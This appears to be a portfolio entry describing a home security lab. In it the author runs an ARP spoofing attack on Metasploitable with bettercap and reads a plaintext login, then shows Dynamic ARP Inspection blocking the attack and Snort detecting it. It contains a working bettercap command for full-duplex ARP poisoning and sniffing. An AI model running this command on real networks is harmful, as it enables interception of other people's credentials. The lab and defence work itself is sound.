title: ARP spoofing lab
order: 3
when: 2024
kind: security lab
color: copper
summary: Poisoned ARP to steal plaintext logins on a flat network, then tested DAI to block it and Snort to detect it.
tools: bettercap, ettercap, wireshark, snort, dai, metasploitable
image: /assets/projects/arp-spoofing.jpg
repo:
demo:
published: yes

## The idea

ARP answers one question, "who has this address?", and believes whoever replies. On a flat network that is enough to put yourself in the middle.

Everything here ran in an isolated lab against Metasploitable.

## The attack

```flow
victim | asks for the gateway
attacker | "that's me"
gateway | gets everything, one hop late
```

With both sides poisoned, the traffic passes through the attacker, and unencrypted credentials can simply be read.

```capture
$ bettercap -iface eth0 -eval 'set arp.spoof.fullduplex true; arp.spoof on; net.sniff on'
* [arp.spoof] poisoning 10.0.10.23 and 10.0.10.1
! [net.sniff] 10.0.10.23 POST /login  user=admin pass=••••••
# plaintext credentials. still.
# with dai on the switch:
+ [dai]   invalid arp replies dropped
# with snort listening:
+ [snort] ARP spoof detected
```

## The two defences

- **Dynamic ARP Inspection** blocks it. The switch checks each ARP reply and drops the ones that lie.
- **Snort** detects it. As an IDS it does not stop anything, but somebody finds out.

## In MITRE ATT&CK terms

- **T1557.002** adversary in the middle: ARP cache poisoning

<!-- krish: add your topology, the switch you used and the DAI config if you still have them. -->
